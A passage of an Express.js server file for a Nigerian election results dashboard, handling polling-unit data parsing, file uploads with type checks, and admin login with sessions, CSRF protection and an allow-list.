const express = require('express');
const cors = require('cors');
const helmet = require('helmet');
const { rateLimit } = require('express-rate-limit');
const crypto = require('crypto');
const fs = require('fs/promises');
const path = require('path');
const Papa = require('papaparse');
require('dotenv').config();

function disableProxyForGoogleAuth() {
  for (const key of ['HTTP_PROXY', 'HTTPS_PROXY', 'ALL_PROXY', 'http_proxy', 'https_proxy', 'all_proxy']) {
    delete process.env[key];
  }
}

disableProxyForGoogleAuth();

const { getFileMetadata, listFilesInFolderTree, searchFiles, readFile, readPopulationData } = require('./drive');
const adminAuth = require('./src/admin-auth');
const { buildPollingUnitDashboardData, normalizeLookupKey } = require('./polling-data');
const { runIngest, loadLatestSnapshot, getIngestStatus, hydrateIngestStatus } = require('./inec-ingest');
const { computeNigeriaKpis } = require('./nigeria-kpis');
const { loadChoropleth, listAvailableDatasets, listAvailableGovStates, listGovCatalog, PARTY_COLORS } = require('./election-results-data');
const {
  buildDataCatalog,
  publicCatalogForClient,
  findCatalogEntry,
  buildDownload,
} = require('./src/data-catalog');
const { buildAnalysisBundle, sliceAnalysisPayload } = require('./election-analysis');
const {
  ensurePollingUnitsSeeded,
  ensureElectionResultsSeeded,
  importPollingUnitsFromCsv,
  queryPollingUnits,
  getPollingDirectoryTree,
  quarantineLegacyElectionResults,
  getDbStatus,
  insertLiveSubmission,
  getLiveSubmissionById,
  listLiveSubmissions,
  updateLiveSubmissionStatus,
  CSV_PATH,
} = require('./db');
const {
  importUploadFiles,
  listBoundaryLayers,
  queryBoundariesGeoJson,
  deleteBoundaryLayer,
  importGeoJson,
  BOUNDARIES_DIR,
} = require('./boundaries-data');
const multer = require('multer');
const editorialStore = require('./src/editorial-store');
const { getSessionSecret: getConfiguredSessionSecret } = require('./src/config');
const { storeSource } = require('./src/storage');
const mapConfigsStore = require('./src/map-configs-store');
const dashboardLayouts = require('./src/dashboard-layouts');
const pageContentStore = require('./src/page-content-store');

const boundaryUpload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 25 * 1024 * 1024, files: 8, parts: 12 },
  fileFilter: (_req, file, callback) => {
    const allowed = /\.(zip|geojson|json|shp|dbf|shx|prj|cpg)$/i.test(file.originalname || '');
    callback(allowed ? null : new Error('Unsupported boundary file type.'), allowed);
  },
});
const sourceUpload = multer({
  storage: multer.memoryStorage(),
  limits: { fileSize: 40 * 1024 * 1024, files: 1, parts: 6 },
  fileFilter: (_req, file, callback) => {
    const allowed = /\.(pdf|csv|json)$/i.test(file.originalname || '');
    callback(allowed ? null : new Error('Source evidence must be PDF, CSV, or JSON.'), allowed);
  },
});

const LIVE_SUBMISSIONS_DIR = process.env.LIVE_SUBMISSIONS_DIR
  ? path.resolve(process.env.LIVE_SUBMISSIONS_DIR)
  : path.join(__dirname, 'data', 'live-submissions');

const liveSubmissionUpload = multer({
  storage: multer.diskStorage({
    destination: (_req, _file, cb) => {
      fs.mkdir(LIVE_SUBMISSIONS_DIR, { recursive: true })
        .then(() => cb(null, LIVE_SUBMISSIONS_DIR))
        .catch((err) => cb(err));
    },
    filename: (_req, file, cb) => {
      const safe = String(file.originalname || 'sheet.jpg')
        .replace(/[^a-zA-Z0-9._-]+/g, '_')
        .slice(0, 80);
      cb(null, `${Date.now()}-${crypto.randomBytes(6).toString('hex')}-${safe}`);
    },
  }),
  limits: { fileSize: 12 * 1024 * 1024, files: 1, parts: 20 },
  fileFilter: (_req, file, callback) => {
    const allowed = /^image\//i.test(file.mimetype || '') || /\.(jpe?g|png|webp|gif|heic)$/i.test(file.originalname || '');
    callback(allowed ? null : new Error('Result sheet must be an image.'), allowed);
  },
});

function hasExpectedMagic(file, boundary = false) {
  const name = String(file?.originalname || '').toLowerCase();
  const buffer = file?.buffer;
  if (!Buffer.isBuffer(buffer) || !buffer.length) return false;
  if (/\.pdf$/.test(name)) return buffer.subarray(0, 5).toString('ascii') === '%PDF-';
  if (/\.zip$/.test(name)) return buffer[0] === 0x50 && buffer[1] === 0x4b;
  if (/\.(geojson|json)$/.test(name)) return /^[\s\uFEFF]*[\[{]/.test(buffer.subarray(0, 1024).toString('utf8'));
  if (/\.(shp|shx)$/.test(name)) return buffer.length >= 4 && buffer.readInt32BE(0) === 9994;
  if (/\.dbf$/.test(name)) return [0x02, 0x03, 0x30, 0x31, 0x32, 0x43, 0x63, 0x83, 0x8b, 0xf5].includes(buffer[0]);
  if (/\.(csv|prj|cpg)$/.test(name)) return !buffer.subarray(0, 4096).includes(0) && (!boundary || buffer.length < 5 * 1024 * 1024);
  return false;
}

const app = express();
const PORT = process.env.PORT || 3000;
const HOST = process.env.HOST || '127.0.0.1';
const LOCAL_BASE_URL = `http://localhost:${PORT}`;
const LOCAL_POPULATION_DATA_PATH = path.join(__dirname, 'data', 'reference', 'population-pvc-data.json');
const LOCAL_POLLING_UNIT_DATA_PATH = path.join(__dirname, 'data', 'reference', 'Nigeria_polling_units.csv');
const ADMIN_SETTINGS_PATH = path.join(__dirname, 'admin-settings.json');
const ADMIN_ACCESS_PATH = path.join(__dirname, 'admin-access.json');
const GOOGLE_CREDENTIALS_PATH = path.join(__dirname, 'credentials.json');
const GOOGLE_TOKEN_PATH = path.join(__dirname, 'token.json');
const ADMIN_COOKIE_NAME = 'election_admin_session';
const PRIMARY_ADMIN_EMAIL = String(process.env.PRIMARY_ADMIN_EMAIL || '').trim().toLowerCase();
const SESSION_TTL_MS = 12 * 60 * 60 * 1000;
const loginRateLimit = rateLimit({
  windowMs: 15 * 60 * 1000,
  limit: 10,
  standardHeaders: 'draft-8',
  legacyHeaders: false,
  message: { error: 'Too many login attempts. Try again later.' },
});
const DEV_SESSION_SECRET = crypto.randomBytes(48).toString('base64url');
const DRIVE_DASHBOARD_FOLDER_NAME = 'Election Dashboard';
const POLLING_UNIT_POINTS_SOURCE_URL =
  'https://github.com/mykeels/inec-polling-units/raw/refs/heads/master/polling-units.csv';
const NIGERIA_BOUNDS = {
  south: 4.0,
  north: 14.9,
  west: 2.5,
  east: 15.8,
};
const SUPPORTED_FILE_TYPES = [
  {
    type: 'data',
    label: 'JSON',
    mimeTypes: ['application/json'],
    extensions: ['.json'],
  },
  {
    type: 'table',
    label: 'CSV',
    mimeTypes: ['text/csv', 'text/plain'],
    extensions: ['.csv'],
  },
  {
    type: 'kml',
    label: 'KML',
    mimeTypes: ['application/vnd.google-earth.kml+xml'],
    extensions: ['.kml'],
  },
  {
    type: 'kml',
    label: 'KMZ',
    mimeTypes: ['application/vnd.google-earth.kmz'],
    extensions: ['.kmz'],
  },
  {
    type: 'image',
    label: 'JPEG',
    mimeTypes: ['image/jpeg'],
    extensions: ['.jpg', '.jpeg'],
  },
  {
    type: 'image',
    label: 'TIFF',
    mimeTypes: ['image/tiff'],
    extensions: ['.tif', '.tiff'],
  },
];

const configuredOrigins = String(process.env.CORS_ORIGINS || process.env.BASE_URL || LOCAL_BASE_URL)
  .split(',').map((value) => value.trim()).filter(Boolean);
if (process.env.NODE_ENV !== 'production') {
  configuredOrigins.push(`http://127.0.0.1:${PORT}`, `http://localhost:${PORT}`);
}
const allowedOrigins = new Set(configuredOrigins);

app.disable('x-powered-by');
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      // EID UI loads React + Babel from unpkg; Babel standalone needs unsafe-eval.
      scriptSrc: ["'self'", "'unsafe-inline'", "'unsafe-eval'", 'https://unpkg.com'],
      styleSrc: ["'self'", "'unsafe-inline'", 'https://fonts.googleapis.com'],
      fontSrc: ["'self'", 'https://fonts.gstatic.com', 'data:'],
      connectSrc: ["'self'", 'https://unpkg.com', 'https://*.inecnigeria.org', 'https://*.inecelectionresults.ng', 'https://*.arcgis.com', 'https://*.googleapis.com', 'https://newsapi.org', 'https://api.gdeltproject.org', 'https://feeds.bbci.co.uk', 'https://*.bbci.co.uk', 'https://mt0.google.com', 'https://mt1.google.com', 'https://mt2.google.com', 'https://mt3.google.com'],
      imgSrc: ["'self'", 'data:', 'blob:', 'https:', 'https://flagcdn.com', 'https://*.google.com', 'https://*.googleapis.com', 'https://*.gstatic.com'],
      workerSrc: ["'self'", 'blob:'],
      upgradeInsecureRequests: process.env.COOKIE_SECURE === 'true' ? [] : null,
    },
  },
  strictTransportSecurity: process.env.COOKIE_SECURE === 'true' ? undefined : false,
  crossOriginEmbedderPolicy: false,
}));
app.use(cors({
  credentials: true,
  origin(origin, callback) {
    if (!origin || allowedOrigins.has(origin)) return callback(null, true);
    return callback(new Error('Cross-origin request denied.'));
  },
}));
app.use(express.json({ limit: '5mb' }));
app.use('/auth', rateLimit({ windowMs: 15 * 60 * 1000, limit: 30, standardHeaders: 'draft-8', legacyHeaders: false }));
app.use('/api/admin', rateLimit({ windowMs: 15 * 60 * 1000, limit: 240, standardHeaders: 'draft-8', legacyHeaders: false }));
app.use('/api/v1/admin', rateLimit({ windowMs: 15 * 60 * 1000, limit: 240, standardHeaders: 'draft-8', legacyHeaders: false }));

const runtimeState = { ready: false, error: null, initializedAt: null };

app.get('/health/live', (_req, res) => res.json({ ok: true }));
app.get('/health/ready', async (_req, res) => {
  const editorial = await editorialStore.readiness();
  const ready = runtimeState.ready && (process.env.NODE_ENV !== 'production' || editorial.ready);
  return res.status(ready ? 200 : 503).json({ ok: ready, initializedAt: runtimeState.initializedAt, editorial, error: runtimeState.error });
});

app.use(['/api/election-results', '/api/elections'], (_req, res, next) => {
  res.setHeader('Deprecation', 'true');
  res.setHeader('Sunset', 'Thu, 31 Dec 2026 23:59:59 GMT');
  res.setHeader('Link', '</api/v1/contests>; rel="successor-version"');
  next();
});

function validUuid(value) {
  return /^[0-9a-f]{8}-[0-9a-f]{4}-[1-5][0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/i.test(String(value || ''));
}

function editorialRequired(_req, res, next) {
  if (!editorialStore.isEnabled()) return res.status(503).json({ error: 'Editorial database is not configured.' });
  return next();
}

function editorialError(res, error) {
  const message = error.message || 'Editorial operation failed.';
  const clientError = /required|invalid|unknown|duplicate|cannot|only|evidence|dataset/i.test(message);
  return res.status(clientError ? 400 : 500).json({ error: message });
}

async function readJsonFile(filePath, fallback) {
  try {
    const contents = await fs.readFile(filePath, 'utf8');
    return JSON.parse(contents);
  } catch (error) {
    if (error.code === 'ENOENT') {
      return fallback;
    }

    throw error;
  }
}

async function writeJsonFile(filePath, data) {
  await fs.writeFile(filePath, JSON.stringify(data, null, 2));
}

function toDisplayCase(value) {
  return String(value || '')
    .trim()
    .toLowerCase()
    .replace(/\s+/g, ' ')
    .replace(/(^|[\s/-])([a-z])/g, (match, prefix, letter) => `${prefix}${letter.toUpperCase()}`);
}

function parseNumericValue(value) {
  const normalized = String(value ?? '').replace(/,/g, '').trim();
  if (!normalized) return null;
  const number = Number(normalized);
  return Number.isFinite(number) ? number : null;
}

function parseCoordinatePair(value) {
  const text = String(value || '').trim();

  if (!text) {
    return null;
  }

  const wktMatch = text.match(/point\s*\(\s*(-?\d+(?:\.\d+)?)\s+(-?\d+(?:\.\d+)?)\s*\)/i);

  if (wktMatch) {
    return {
      longitude: Number(wktMatch[1]),
      latitude: Number(wktMatch[2]),
    };
  }

  const decimalMatch = text.match(/(-?\d+(?:\.\d+)?)\s*,\s*(-?\d+(?:\.\d+)?)/);

  if (decimalMatch) {
    return {
      latitude: Number(decimalMatch[1]),
      longitude: Number(decimalMatch[2]),
    };
  }

  return null;
}

function isWithinNigeriaBounds(latitude, longitude) {
  return (
    Number.isFinite(latitude) &&
    Number.isFinite(longitude) &&
    latitude >= NIGERIA_BOUNDS.south &&
    latitude <= NIGERIA_BOUNDS.north &&
    longitude >= NIGERIA_BOUNDS.west &&
    longitude <= NIGERIA_BOUNDS.east
  );
}

function buildPollingUnitAddressQuery(row) {
  return [row.name, row.ward, row.lga, row.state, 'Nigeria']
    .map((part) => String(part || '').trim())
    .filter(Boolean)
    .join(', ');
}

function getFieldValue(row, candidates = []) {
  if (!row) return null;
  const entries = Object.entries(row).map(([key, value]) => [normalizeLookupKey(key), value]);
  for (const candidate of candidates) {
    const want = normalizeLookupKey(candidate);
    const hit = entries.find(([key]) => key === want);
    if (hit && hit[1] != null && String(hit[1]).trim() !== '') return hit[1];
  }
  return null;
}

function normalizePollingUnitPointRow(row) {
  const state = toDisplayCase(
    getFieldValue(row, ['state', 'state_name', 'stateName', 'lga_state', 'location_state']) ||
      row.State ||
      row.STATE
  );
  const lga = toDisplayCase(
    getFieldValue(row, ['lga', 'lg', 'lga_name', 'lgaName', 'local_government_area', 'localgovernmentarea']) ||
      getFieldValue(row, ['local_government_name']) ||
      row.LGA ||
      row.lga_name
  );
  const ward = toDisplayCase(
    getFieldValue(row, ['ward', 'ward_name', 'wardName']) || row.WARD || row.ward_name
  );
  const pollingUnit = toDisplayCase(
    getFieldValue(row, [
      'polling_unit',
      'pollingunit',
      'polling_unit_name',
      'pollingunitname',
      'pu_name',
      'location',
      'name',
    ]) ||
      row.polling_unit_name ||
      row.name
  );
  const sourceName = String(getFieldValue(row, ['location', 'name']) || row.location || row.name || '').trim();
  const address = String(getFieldValue(row, ['location']) || row.location || '').trim();

  const latitudeCandidates = [
    'lat',
    'latitude',
    'location.latitude',
    'gps_latitude',
    'gpslat',
    'y',
    'northing',
  ];
  const longitudeCandidates = [
    'long',
    'longitude',
    'location.longitude',
    'lng',
    'lon',
    'long',
    'gps_longitude',
    'gpslng',
    'x',
    'easting',
  ];

  let latitude = parseNumericValue(getFieldValue(row, latitudeCandidates));
  let longitude = parseNumericValue(getFieldValue(row, longitudeCandidates));
  const sourceHasCoordinates = Number.isFinite(latitude) && Number.isFinite(longitude);

  if (!Number.isFinite(latitude) || !Number.isFinite(longitude)) {
    // `location` is an address/name field in the canonical INEC CSV. Parsing its
    // street and polling-unit numbers as a coordinate pair creates false points.
    const coordinateText = getFieldValue(row, ['coordinates', 'coordinate', 'geo', 'point']);
    const parsedPair = parseCoordinatePair(coordinateText);

    if (parsedPair) {
      latitude = parsedPair.latitude;
      longitude = parsedPair.longitude;
    }
  }

  return {
    state,
    lga,
    ward,
    pollingUnit,
    latitude,
    longitude,
    sourceHasCoordinates,
    code: String(
      // Prefer full delimitation code (e.g. 37/06/02/061) over short pu_code (061).
      getFieldValue(row, ['code', 'polling_unit_code', 'pollingunitcode', 'pu_code']) || ''
    ).trim(),
    name: sourceName,
    address,
    addressQuery: buildPollingUnitAddressQuery({ name: sourceName, ward, lga, state }),
  };
}

function parseBBox(value) {
  if (!value) {
    return null;
  }

  const parts = String(value)
    .split(',')
    .map((part) => Number(part.trim()));

  if (parts.length !== 4 || parts.some((part) => !Number.isFinite(part))) {
    return null;
  }

  const [west, south, east, north] = parts;
  return { west, south, east, north };
}

function isPointInsideBBox(point, bbox) {
  if (!bbox) {
    return true;
  }

  return (
    point.longitude >= bbox.west &&
    point.longitude <= bbox.east &&
    point.latitude >= bbox.south &&
    point.latitude <= bbox.north
  );
}

let pollingUnitPointsCache = null;
let localPollingPointsCache = null;
let pollingTreeCache = null;
let pollingTreePromise = null;

async function loadLocalPollingUnitCoordinateOverrides() {
  try {
    const csvText = await fs.readFile(LOCAL_POLLING_UNIT_DATA_PATH, 'utf8');
    const parsed = Papa.parse(csvText, {
      header: true,
      skipEmptyLines: true,
      transformHeader: (header) => String(header || '').trim(),
    });

    if (parsed.errors?.length) {
      console.warn('Local polling CSV parsed with warnings:', parsed.errors[0]);
    }

    const overrides = new Map();

    for (const row of parsed.data || []) {
      const code = String(getFieldValue(row, ['code']) || '').trim();
      const latitude = parseNumericValue(getFieldValue(row, ['lat', 'latitude', 'location.latitude']));
      const longitude = parseNumericValue(getFieldValue(row, ['long', 'longitude', 'location.longitude']));

      if (!code || !Number.isFinite(latitude) || !Number.isFinite(longitude)) {
        continue;
      }

      overrides.set(code, {
        latitude,
        longitude,
        geometrySource: 'csv-latlong',
      });
    }

    return overrides;
  } catch (error) {
    if (error.code === 'ENOENT') {
      return new Map();
    }

    throw error;
  }
}

async function loadLocalPollingUnitPoints() {
  if (localPollingPointsCache) return localPollingPointsCache;
  const csvText = await fs.readFile(LOCAL_POLLING_UNIT_DATA_PATH, 'utf8');
  const parsed = Papa.parse(csvText, {
    header: true,
    skipEmptyLines: true,
    transformHeader: (header) => String(header || '').trim(),
  });

  if (parsed.errors?.length) {
    console.warn('Local polling unit CSV parsed with warnings:', parsed.errors[0]);
  }

  localPollingPointsCache = (parsed.data || [])
    .map((row) => normalizePollingUnitPointRow(row))
    .filter((point) => point.state && point.lga && point.code);
  return localPollingPointsCache;
}

async function loadLocalPollingUnitPointsForArea({ state, lga } = {}) {
  const csvText = await fs.readFile(LOCAL_POLLING_UNIT_DATA_PATH, 'utf8');
  const [header, ...lines] = csvText.split(/\r?\n/);
  const stateKey = normalizeLookupKey(state);
  const lgaKey = normalizeLookupKey(lga);
  const matchingLines = lines.filter((line) => {
    const columns = line.split(',', 4);
    return normalizeLookupKey(columns[1]) === stateKey &&
      (!lgaKey || normalizeLookupKey(columns[2]) === lgaKey);
  });

  const parsed = Papa.parse([header, ...matchingLines].join('\n'), {
    header: true,
    skipEmptyLines: true,
    transformHeader: (column) => String(column || '').trim(),
  });

  return (parsed.data || [])
    .map((row) => normalizePollingUnitPointRow(row))
    .filter((point) => point.state && point.lga && point.code);
}

async function resolvePollingUnitCoordinates(points) {
  return points.map((point) => {
    const sourceLatitude = point.latitude;
    const sourceLongitude = point.longitude;
    const sourceIsValid = isWithinNigeriaBounds(sourceLatitude, sourceLongitude);
    return {
      ...point,
      sourceLatitude,
      sourceLongitude,
      latitude: sourceIsValid ? sourceLatitude : null,
      longitude: sourceIsValid ? sourceLongitude : null,
      geometrySource: sourceIsValid ? (point.geometrySource || 'source-provided') : 'unavailable',
      sourceCoordinatesAvailable: sourceIsValid,
      coordinateStatus: sourceIsValid ? 'source-provided' : 'unavailable',
    };
  });
}

async function loadPollingUnitPoints() {
  if (pollingUnitPointsCache) {
    return pollingUnitPointsCache;
  }

  let points;
  try {
    const response = await fetch(POLLING_UNIT_POINTS_SOURCE_URL, {
      headers: { accept: 'text/csv' },
      signal: AbortSignal.timeout(12000),
    });

    if (!response.ok) {
      throw new Error(`Failed to load polling unit points: ${response.status}`);
    }

    const csvText = await response.text();
    const parsed = Papa.parse(csvText, {
      header: true,
      skipEmptyLines: true,
      transformHeader: (header) => String(header || '').trim(),
    });

    if (parsed.errors?.length) {
      console.warn('Polling unit points CSV parsed with warnings:', parsed.errors[0]);
    }

    points = (parsed.data || []).map((row) => normalizePollingUnitPointRow(row)).filter(Boolean);
  } catch (error) {
    console.warn('Remote polling point source unavailable; using local polling-unit CSV:', error.message || error);
    points = await loadLocalPollingUnitPoints();
  }

  const localOverrides = await loadLocalPollingUnitCoordinateOverrides();
  const mergedPoints = points.map((point) => {
    const override = localOverrides.get(point.code);

    if (!override) {
      return point;
    }

    return {
      ...point,
      ...override,
      overrideCoordinates: true,
    };
  });

  const resolvedPoints = await resolvePollingUnitCoordinates(mergedPoints);

  pollingUnitPointsCache = resolvedPoints;
  return resolvedPoints;
}

// Load and resolve only the selected area for interactive map requests. This
// avoids sending the entire national register before the user chooses a state.
async function loadPollingUnitPointsForArea({ state, lga } = {}) {
  const areaPoints = await loadLocalPollingUnitPointsForArea({ state, lga });
  return resolvePollingUnitCoordinates(areaPoints);
}

function pickNormalizedKey(obj, name) {
  if (!obj || !name) return null;
  if (Object.prototype.hasOwnProperty.call(obj, name)) return name;
  const key = normalizeLookupKey(name);
  return Object.keys(obj).find((item) => normalizeLookupKey(item) === key) || null;
}

async function getPollingTree() {
  if (pollingTreeCache) return pollingTreeCache;
  if (!pollingTreePromise) {
    pollingTreePromise = (async () => {
      ensurePollingUnitsSeeded(normalizePollingUnitPointRow);
      pollingTreeCache = getPollingDirectoryTree();
      return pollingTreeCache;
    })();
  }
  return pollingTreePromise;
}

async function loadPollingUnitPointsFromDb(filters = {}) {
  ensurePollingUnitsSeeded(normalizePollingUnitPointRow);
  return queryPollingUnits(filters);
}

function buildPollingUnitPointResponse(points, { state, lga, ward, q, bbox, limit } = {}) {
  const stateKey = normalizeLookupKey(state);
  const lgaKey = normalizeLookupKey(lga);
  const wardKey = normalizeLookupKey(ward);
  const queryKey = normalizeLookupKey(q);
  const max = Number(limit) > 0 ? Number(limit) : 0;
  const filteredPoints = [];

  for (const point of points) {
    if (stateKey && normalizeLookupKey(point.state) !== stateKey) continue;
    if (lgaKey && normalizeLookupKey(point.lga) !== lgaKey) continue;
    if (wardKey && normalizeLookupKey(point.ward) !== wardKey) continue;
    if (!isPointInsideBBox(point, bbox)) continue;
    if (queryKey) {
      const hay = normalizeLookupKey(
        [point.pollingUnit, point.name, point.ward, point.lga, point.state, point.code].join(' ')
      );
      if (!hay.includes(queryKey)) continue;
    }
    filteredPoints.push({
      ...point,
      state: point.state || '',
      lga: point.lga || '',
      ward: point.ward || '',
      pollingUnit: point.pollingUnit || '',
      address: point.address || point.name || '',
    });
    if (max && filteredPoints.length >= max) break;
  }

  return filteredPoints;
}

async function isServerDriveConfigured() {
  try {
    await fs.access(GOOGLE_CREDENTIALS_PATH);
    await fs.access(GOOGLE_TOKEN_PATH);
    return true;
  } catch {
    return false;
  }
}

function parseCookies(req) {
  const header = req.headers.cookie || '';
  return Object.fromEntries(
    header
      .split(';')
      .map((entry) => entry.trim())
      .filter(Boolean)
      .map((entry) => {
        const separatorIndex = entry.indexOf('=');
        const name = separatorIndex >= 0 ? entry.slice(0, separatorIndex) : entry;
        const value = separatorIndex >= 0 ? entry.slice(separatorIndex + 1) : '';
        return [name, decodeURIComponent(value)];
      })
  );
}

function getSessionSecret() {
  const configured = getConfiguredSessionSecret();
  if (configured) return configured;
  if (process.env.NODE_ENV === 'production') {
    throw new Error('ADMIN_SESSION_SECRET is required in production.');
  }
  return DEV_SESSION_SECRET;
}

function timingSafeTextEqual(left, right) {
  const a = Buffer.from(String(left || ''));
  const b = Buffer.from(String(right || ''));
  return a.length === b.length && crypto.timingSafeEqual(a, b);
}

async function readSession(req) {
  const token = parseCookies(req)[ADMIN_COOKIE_NAME];
  return editorialStore.getAdminSession(token);
}

function setCookie(res, name, value, maxAgeMs) {
  const maxAge = Math.floor(maxAgeMs / 1000);
  const secure = process.env.COOKIE_SECURE === 'true' ? '; Secure' : '';
  appendCookie(
    res,
    `${name}=${encodeURIComponent(value)}; Path=/; HttpOnly; SameSite=Lax; Max-Age=${maxAge}${secure}`
  );
}

function clearCookie(res, name) {
  appendCookie(res, `${name}=; Path=/; HttpOnly; SameSite=Lax; Max-Age=0`);
}

function appendCookie(res, cookie) {
  const existing = res.getHeader('Set-Cookie');

  if (!existing) {
    res.setHeader('Set-Cookie', cookie);
    return;
  }

  res.setHeader('Set-Cookie', Array.isArray(existing) ? [...existing, cookie] : [existing, cookie]);
}

async function getAdminAccess() {
  const access = await readJsonFile(ADMIN_ACCESS_PATH, { admins: [] });
  const admins = new Set(Array.isArray(access.admins) ? access.admins : []);

  return { admins: [...admins].map((email) => String(email).trim().toLowerCase()).filter(Boolean).sort() };
}

async function isAllowedAdmin(email) {
  return adminAuth.isEmailAllowListed(email);
}

async function requireAdminApi(req, res, next) {
  const session = await readSession(req);
  if (session && (await isAllowedAdmin(session.email))) {
    req.admin = session;
    return next();
  }
  return res.status(401).json({ error: 'Admin access required.' });
}

async function requireAdminWrite(req, res, next) {
  return requireAdminApi(req, res, () => {
    const supplied = req.get('x-csrf-token') || '';
    if (!supplied || !timingSafeTextEqual(supplied, req.admin.csrfToken)) {
      return res.status(403).json({ error: 'A valid CSRF token is required.' });
    }
    return next();
  });
}

async function requirePrimaryAdminApi(req, res, next) {
  await requireAdminApi(req, res, () => {
    if ((req.admin.email || '').toLowerCase() !== PRIMARY_ADMIN_EMAIL) {
      return res.status(403).json({ error: 'Only the primary admin can manage admin access.' });
    }

    return next();
  });
}

async function requirePrimaryAdminWrite(req, res, next) {
  return requireAdminWrite(req, res, () => {
    if ((req.admin.email || '').toLowerCase() !== PRIMARY_ADMIN_EMAIL) {
      return res.status(403).json({ error: 'Only the primary admin can manage admin access.' });
    }
    return next();
  });
}

async function requireAdminPage(req, res, next) {
  const session = await readSession(req);

  if (!session || !(await isAllowedAdmin(session.email))) {
    return res.redirect('/admin-login.html');
  }

  req.admin = session;
  return next();
}

function getBaseUrl(req) {
  return process.env.BASE_URL || LOCAL_BASE_URL;
}

async function readAdminSettings() {
  return readJsonFile(ADMIN_SETTINGS_PATH, {
    populationSource: {
      mode: 'local',
      fileId: '',
      mimeType: '',
      name: 'Local population-pvc-data.json',
      updatedAt: '',
      updatedBy: '',
    },
  });
}

async function getPopulationSource(req) {
  const settings = await readAdminSettings();
  const savedSource = settings.populationSource || {};

  return {
    fileId: process.env.POPULATION_DATA_FILE_ID || savedSource.fileId || '',
    mimeType: process.env.POPULATION_DATA_MIME_TYPE || savedSource.mimeType || '',
  };
}

function sanitizeDriveSearchTerm(value) {
  return String(value || '').replace(/\\/g, '\\\\').replace(/'/g, "\\'").trim();
}

async function getDashboardDriveFolder() {
  const folderName = sanitizeDriveSearchTerm(DRIVE_DASHBOARD_FOLDER_NAME);
  const folders = await searchFiles(
    `name = '${folderName}' and mimeType = 'application/vnd.google-apps.folder' and trashed = false`
  );

  return folders[0] || null;
}

function getSupportedPopulationFileQuery(extraCondition = '') {
  return [
    'trashed = false',
    extraCondition,
    "(" +
      [
        "mimeType = 'application/json'",
        "mimeType = 'text/csv'",
      ].join(' or ') +
      ")",
  ]
    .filter(Boolean)
    .join(' and ');
}

function isSupportedPopulationFile(file) {
  return [
    'application/json',
    'text/csv',
    'text/plain',
  ].includes(file.mimeType);
}

async function getDashboardDriveDataFiles() {
  const folder = await getDashboardDriveFolder();

  if (!folder) {
    return [];
  }

  const files = await listFilesInFolderTree(folder);
  return files.filter(isSupportedPopulationFile).sort((a, b) => a.path.localeCompare(b.path));
}

app.get('/auth/google', (_req, res) => {
  return res.redirect(302, '/admin-login.html');
});

app.get('/auth/google/callback', (_req, res) => {
  return res.status(410).send('Google admin sign-in has been removed. Use the local admin login at /admin-login.html.');
});

app.post('/auth/logout', requireAdminWrite, async (req, res) => {
  await editorialStore.deleteAdminSession(parseCookies(req)[ADMIN_COOKIE_NAME]);
  clearCookie(res, ADMIN_COOKIE_NAME);
  return res.json({ ok: true });
});

app.post('/api/admin/login', loginRateLimit, async (req, res) => {
  try {
    if (!(await adminAuth.isLocalAdminConfigured())) {
      return res.status(503).json({
        error: 'Admin login is not configured. Set ADMIN_USERNAME and ADMIN_PASSWORD (or ADMIN_PASSWORD_HASH), or create data/admin-credentials.json.',
      });
    }

    if (!editorialStore.isEnabled()) {
      return res.status(503).json({ error: 'Editorial database is not configured; admin sessions are unavailable.' });
    }

    const ready = await editorialStore.readiness();
    if (!ready.ready) {
      return res.status(503).json({ error: 'Admin sessions are not ready yet. Try again shortly.' });
    }

    const username = String(req.body?.username || req.body?.email || '').trim();
    const password = String(req.body?.password || '');

    if (!username || !password) {
      return res.status(400).json({ error: 'Username and password are required.' });
    }

    if (password.length > adminAuth.MAX_PASSWORD_LENGTH) {
      return res.status(400).json({ error: 'Invalid username or password.' });
    }

    const user = await adminAuth.authenticateLocalAdmin(username, password);
    if (!user) {
      return res.status(401).json({ error: 'Invalid username or password.' });
    }

    // Credential-file / env-bootstrap users are admins. Sync the allow-list so a
    // missing or stale admin-access.json (common in Docker images) cannot 403 a
    // valid password login.
    try {
      await adminAuth.ensureEmailOnAllowList(user.email);
    } catch (error) {
      console.warn('Unable to sync admin allow-list after login:', error.message || error);
    }

    if (!(await isAllowedAdmin(user.email))) {
      return res.status(403).json({ error: 'This account is not on the admin allow-list.' });
    }

    const session = await editorialStore.createAdminSession({
      email: user.email,
      name: user.name,
      picture: '',
    }, SESSION_TTL_MS);
    setCookie(res, ADMIN_COOKIE_NAME, session.token, SESSION_TTL_MS);
    return res.json({
      ok: true,
      email: user.email,
      name: user.name,
      csrfToken: session.csrfToken,
    });
  } catch (error) {
    console.error('Error handling /api/admin/login:', error.message || error);
    return res.status(500).json({ error: 'Unable to complete admin sign-in.' });
  }
});

app.get('/api/admin/verify', requireAdminApi, (req, res) => res.json({ success: true, admin: req.admin }));

app.get('/admin.html', requireAdminPage, (req, res) => {
  return res.sendFile(path.join(__dirname, 'public', 'admin.html'));
});

app.get('/api/admin/me', requireAdminApi, (req, res) => {
  return res.json({
    email: req.admin.email,
    name: req.admin.name,
    isPrimary: (req.admin.email || '').toLowerCase() === PRIMARY_ADMIN_EMAIL,
    csrfToken: req.admin.csrfToken,
  });
});

app.get('/api/admin/access', requirePrimaryAdminApi, async (req, res) => {
  const access = await getAdminAccess();
  return res.json(access);
});

app.post('/api/admin/access', requirePrimaryAdminWrite, async (req, res) => {
  const email = String(req.body.email || '').trim().toLowerCase();

  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
    return res.status(400).json({ error: 'Enter a valid email address.' });
  }

  const access = await getAdminAccess();
  const admins = [...new Set([...access.admins, email])].sort();
  await writeJsonFile(ADMIN_ACCESS_PATH, { admins });
  return res.json({ admins });
});

app.delete('/api/admin/access/:email', requirePrimaryAdminWrite, async (req, res) => {
  const email = String(req.params.email || '').trim().toLowerCase();

  if (email === PRIMARY_ADMIN_EMAIL) {
    return res.status(400).json({ error: 'The primary admin cannot be removed.' });
  }

  const access = await getAdminAccess();
  const admins = access.admins.filter((adminEmail) => adminEmail !== email);
  await writeJsonFile(ADMIN_ACCESS_PATH, { admins });
  return res.json({ admins });
});

app.get('/api/admin/population-source', requireAdminApi, async (req, res) => {
  const settings = await readAdminSettings();
  return res.json(settings.populationSource);
});

app.post('/api/admin/population-source', requireAdminWrite, async (req, res) => {
